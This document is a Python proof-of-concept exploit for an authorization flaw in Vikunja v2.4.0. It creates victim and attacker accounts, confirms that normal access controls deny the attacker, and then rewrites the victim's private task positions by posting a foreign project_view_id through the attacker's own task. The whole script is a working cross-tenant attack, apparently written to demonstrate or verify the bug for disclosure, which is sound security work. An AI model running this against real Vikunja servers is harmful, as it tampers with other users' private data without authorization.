#!/usr/bin/env python3
"""Vikunja v2.4.0: cross-tenant write to another user's project-view task positions
via POST /api/v1/tasks/{own_task}/position with a foreign project_view_id."""
import json, sys, random, urllib.request, urllib.error

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:3456").rstrip("/") + "/api/v1"

def req(method, path, body=None, tok=None):
    data = json.dumps(body).encode() if body is not None else None
    r = urllib.request.Request(BASE + path, data=data, method=method,
                               headers={"Content-Type": "application/json"})
    if tok:
        r.add_header("Authorization", "Bearer " + tok)
    try:
        with urllib.request.urlopen(r, timeout=30) as x:
            raw = x.read()
            return x.status, (json.loads(raw) if raw else None)
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace")[:300]

def fail(msg):
    print("FAIL:", msg)
    print("PROOF: FAILED")
    sys.exit(1)

def new_user(prefix):
    name = "%s%d" % (prefix, random.randint(10**6, 10**9))
    pw = "Passw0rd!%d" % random.randint(1000, 9999)
    st, b = req("POST", "/register", {"username": name, "email": name + "@example.com", "password": pw})
    if st not in (200, 201):
        fail("register %s: %s %s" % (name, st, b))
    st, b = req("POST", "/login", {"username": name, "password": pw})
    if st != 200:
        fail("login %s: %s %s" % (name, st, b))
    return b["token"]

def view_positions(pid, vid, tok):
    st, b = req("GET", "/projects/%d/views/%d/tasks" % (pid, vid), tok=tok)
    if st != 200 or not isinstance(b, list):
        fail("victim cannot list own view: %s %s" % (st, b))
    return {t["id"]: t["position"] for t in b}

try:
    victim = new_user("victim")
    attacker = new_user("attacker")

    # Victim: private project with two tasks
    st, proj = req("PUT", "/projects", {"title": "victim private"}, victim)
    if st not in (200, 201):
        fail("create project: %s %s" % (st, proj))
    pid = proj["id"]
    views = proj.get("views") or req("GET", "/projects/%d/views" % pid, tok=victim)[1]
    list_view = next(v for v in views if v["view_kind"] == "list")
    vid = list_view["id"]
    for title in ("victim task A", "victim task B"):
        st, b = req("PUT", "/projects/%d/tasks" % pid, {"title": title}, victim)
        if st not in (200, 201):
            fail("create task: %s %s" % (st, b))

    before = view_positions(pid, vid, victim)
    if len(before) < 2:
        fail("unexpected victim view contents %s" % before)
    # target the victim task with the highest position (no right neighbour -> always resolvable)
    target_id = max(before, key=lambda k: before[k])
    target_pos = before[target_id]
    print("victim project %d, list view %d, positions before: %s" % (pid, vid, before))

    # ---- Control: the permission rules deny the attacker access to this project/view ----
    st1, _ = req("GET", "/projects/%d" % pid, tok=attacker)
    st2, _ = req("GET", "/projects/%d/views/%d/tasks" % (pid, vid), tok=attacker)
    st3, _ = req("POST", "/tasks/%d/position" % target_id,
                 {"project_view_id": vid, "position": 1.0}, attacker)
    print("control: attacker GET project -> %s, GET view tasks -> %s, set position of victim task -> %s"
          % (st1, st2, st3))
    if st1 not in (401, 403, 404) or st2 not in (401, 403, 404) or st3 not in (401, 403, 404):
        fail("control did not hold (attacker already has access?)")
    if view_positions(pid, vid, victim) != before:
        fail("victim positions changed during control")

    # ---- Gap: attacker uses their OWN task but the victim's project_view_id ----
    st, ap = req("PUT", "/projects", {"title": "attacker own"}, attacker)
    if st not in (200, 201):
        fail("attacker project: %s %s" % (st, ap))
    st, at = req("PUT", "/projects/%d/tasks" % ap["id"], {"title": "attacker task"}, attacker)
    if st not in (200, 201):
        fail("attacker task: %s %s" % (st, at))

    st, b = req("POST", "/tasks/%d/position" % at["id"],
                {"project_view_id": vid, "position": target_pos}, attacker)
    print("attack: POST /tasks/%d/position {project_view_id:%d, position:%s} -> %s %s"
          % (at["id"], vid, target_pos, st, b))
    if st != 200:
        fail("attack request rejected")

    after = view_positions(pid, vid, victim)
    print("victim positions after: %s" % after)
    if set(after) != set(before):
        fail("unexpected task set change")
    if after[target_id] == before[target_id]:
        fail("victim task position not modified")
    print("Victim task %d position in victim's view %d was rewritten by attacker: %s -> %s"
          % (target_id, vid, before[target_id], after[target_id]))
    print("PROOF: OK")
    sys.exit(0)
except SystemExit:
    raise
except Exception as e:
    fail("exception: %r" % e)
